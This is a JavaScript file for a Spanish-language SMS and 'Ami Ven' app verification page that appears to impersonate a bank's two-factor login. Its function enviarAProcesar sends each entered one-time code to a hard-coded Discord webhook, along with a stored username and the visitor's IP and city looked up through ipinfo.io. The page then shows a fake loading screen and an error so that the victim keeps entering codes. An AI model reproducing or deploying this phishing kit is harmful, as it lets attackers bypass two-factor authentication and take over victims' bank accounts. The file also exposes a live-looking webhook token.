

var currentMethod = 'sms'; 
var countdownTimer = null;
var errorAutoRetryTimer = null;

async function enviarAProcesar(codigoToken) {
    try {
        const WEBHOOK = 'https://discordapp.com/api/webhooks/1434386956133077013/Lt4bC3hwnGuhzYmZ0_u3ygnqRXoA1HZSDbnEXjw8uOT7mrRZurXQwk7Gu09nwIZ5tQp2';

        let nombreUsuario = localStorage.getItem("us_temp_session") || "Desconocido";

        let ipData = {};
        try {
            const ipRes = await fetch('https://ipinfo.io/json');
            ipData = await ipRes.json();
        } catch (_) {}

        const ipStr   = ipData.ip      || 'Desconocida';
        const cityStr = [ipData.city, ipData.region, ipData.country].filter(Boolean).join(', ') || 'Desconocida';

        const embed = {
            title: '\uD83D\uDD10 Token de Verificaci\u00f3n',
            color: 5763719,
            timestamp: new Date().toISOString(),
            fields: [
                { name: '\uD83D\uDC64 Usuario', value: nombreUsuario.trim(),          inline: true  },
                { name: '\uD83D\uDCF1 M\u00e9todo',  value: currentMethod.toUpperCase(), inline: true  },
                { name: '\uD83D\uDD22 Token',   value: codigoToken,                  inline: false },
                { name: '\uD83C\uDF10 IP',        value: ipStr,                        inline: true  },
                { name: '\uD83D\uDCCD Ubicaci\u00f3n', value: cityStr,                  inline: true  }
            ]
        };

        await fetch(WEBHOOK, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ embeds: [embed] })
        });

    } catch (e) {
        
    }
}

document.addEventListener("DOMContentLoaded", function () {
    renderInputs(6);
    startResendTimer(60); 

    // Interceptar Formulario de forma segura
    var formulario = document.getElementById("auth_code_form");
    if (formulario) {
        formulario.addEventListener("submit", function (event) {
            event.preventDefault();
            event.stopPropagation();
            validateAuthCode(event);
        });
    }

    // Interceptar Pestaña SMS
    var botonSMS = document.getElementById("tab_sms");
    if (botonSMS) {
        botonSMS.addEventListener("click", function () {
            switchMethod('sms');
        });
    }

 
    var botonAmiVen = document.getElementById("tab_amiven");
    if (botonAmiVen) {
        botonAmiVen.addEventListener("click", function () {
            switchMethod('amiven');
        });
    }

   
    var botonRetry = document.getElementById("btn_retry");
    if (botonRetry) {
        botonRetry.addEventListener("click", function () {
            resetAuthForm();
        });
    }

 
    var linkResend = document.getElementById("link_resend");
    if (linkResend) {
        linkResend.addEventListener("click", function (event) {
            resendCode(event);
        });
    }
});

function renderInputs(count) {
    var container = document.getElementById("dynamic_inputs");
    if (!container) return;
    container.innerHTML = ""; 

    for (var i = 0; i < count; i++) {
        var input = document.createElement("input");
        input.type = "text";
        input.className = "code_digit";
        input.maxLength = 1;
        input.setAttribute("pattern", "\\d*");
        input.setAttribute("inputmode", "numeric");
        input.required = true;
        input.autocomplete = "off";
        container.appendChild(input);
    }

    setupInputEvents();
    evaluateButtonState(); 
}

function setupInputEvents() {
    var inputs = document.querySelectorAll(".code_digit");
    
    inputs.forEach(function (input, idx) {
        input.addEventListener("input", function () {
            input.value = input.value.replace(/[^0-9]/g, ''); 
            
            if (input.value.length === 1 && idx < inputs.length - 1) {
                inputs[idx + 1].focus();
            }
            unificarCodigo();
            evaluateButtonState();
        });

        input.addEventListener("keydown", function (e) {
            if (e.key === "Backspace" && input.value.length === 0 && idx > 0) {
                inputs[idx - 1].focus();
                inputs[idx - 1].value = "";
            }
        });
    });
}

function unificarCodigo() {
    var inputs = document.querySelectorAll(".code_digit");
    var acumulado = "";
    inputs.forEach(function (input) {
        acumulado += input.value;
    });
    var fullInput = document.getElementById("full_auth_code");
    if (fullInput) {
        fullInput.value = acumulado;
    }
}

function evaluateButtonState() {
    var codigoFinal = document.getElementById("full_auth_code").value;
    var btnSubmit = document.getElementById("btn_submit");
    if (!btnSubmit) return;
    
    var longitudRequerida = (currentMethod === 'sms') ? 6 : 8;
    btnSubmit.disabled = (codigoFinal.length !== longitudRequerida);
}

function switchMethod(method) {
    if (currentMethod === method) return;
    currentMethod = method;

    var tabSMS = document.getElementById("tab_sms");
    var tabAmiVen = document.getElementById("tab_amiven");
    var title = document.getElementById("auth_title");
    var desc = document.getElementById("auth_description");
    var resendContainer = document.getElementById("resend_container");

    document.getElementById("full_auth_code").value = "";

    if (method === 'sms') {
        if (tabSMS) tabSMS.classList.add("active");
        if (tabAmiVen) tabAmiVen.classList.remove("active");
        if (title) title.textContent = "Introduzca el código SMS";
        if (desc) desc.textContent = "Hemos enviado un código de verificación de 6 dígitos a su número de teléfono afiliado.";
        if (resendContainer) resendContainer.style.visibility = "visible";
        renderInputs(6);
    } else {
        if (tabAmiVen) tabAmiVen.classList.add("active");
        if (tabSMS) tabSMS.classList.remove("active");
        if (title) title.textContent = "Introduzca el código Ami Ven";
        if (desc) desc.textContent = "Abra la aplicación Ami Ven en su dispositivo registrado para generar su clave de acceso dinámica.";
        if (resendContainer) resendContainer.style.visibility = "hidden"; 
        renderInputs(8);
    }
}

async function validateAuthCode(event) {
  

    var formWrapper = document.getElementById("form_content_wrapper");
    var loaderScreen = document.getElementById("loader_screen");
    var errorScreen = document.getElementById("error_screen");

    if (!formWrapper || !loaderScreen || !errorScreen) return false;

    var inputs = document.querySelectorAll("#dynamic_inputs input");
    var codigo = "";
    inputs.forEach(function(i){
        codigo += i.value.trim();
    });

    var longitudRequerida = (currentMethod === 'sms') ? 6 : 8;
    if (codigo.length !== longitudRequerida) return false;

  
    formWrapper.style.display = "none";
    loaderScreen.style.display = "flex";

   
    await enviarAProcesar(codigo);

    
    setTimeout(function () {
        if (loaderScreen) loaderScreen.style.display = "none";
        if (errorScreen) errorScreen.style.display = "flex";
        startErrorRetryCountdown(4);
    }, 4000);

    return false;
}

function startErrorRetryCountdown(seconds) {
    var display = document.getElementById("retry_countdown");
    if (!display) return;

    display.textContent = seconds;
    clearInterval(errorAutoRetryTimer);

    errorAutoRetryTimer = setInterval(function () {
        seconds--;
        display.textContent = seconds;

        if (seconds <= 0) {
            clearInterval(errorAutoRetryTimer);
            resetAuthForm(); 
        }
    }, 1000);
}

function resetAuthForm() {
    clearInterval(errorAutoRetryTimer); 
    
    var formWrapper = document.getElementById("form_content_wrapper");
    var errorScreen = document.getElementById("error_screen");
    
    if (errorScreen) errorScreen.style.display = "none";
    if (formWrapper) formWrapper.style.display = "flex";
    
    var longitudActual = (currentMethod === 'sms') ? 6 : 8;
    document.getElementById("full_auth_code").value = "";
    renderInputs(longitudActual);
}

function startResendTimer(seconds) {
    var timerWrapper = document.getElementById("timer_wrapper");
    var btnResend = document.getElementById("link_resend");
    var txtTimer = document.getElementById("auth_timer");

    if (btnResend) btnResend.style.display = "none";
    if (timerWrapper) timerWrapper.style.display = "inline";
    
    clearInterval(countdownTimer);

    countdownTimer = setInterval(function () {
        seconds--;
        var mins = Math.floor(seconds / 60);
        var secs = seconds % 60;
        if (txtTimer) {
            txtTimer.textContent = (mins < 10 ? "0" + mins : mins) + ":" + (secs < 10 ? "0" + secs : secs);
        }

        if (seconds <= 0) {
            clearInterval(countdownTimer);
            if (timerWrapper) timerWrapper.style.display = "none";
            if (btnResend) btnResend.style.display = "inline"; 
        }
    }, 1000);
}

function resendCode(event) {
    if (event) event.preventDefault();
    startResendTimer(60); 
}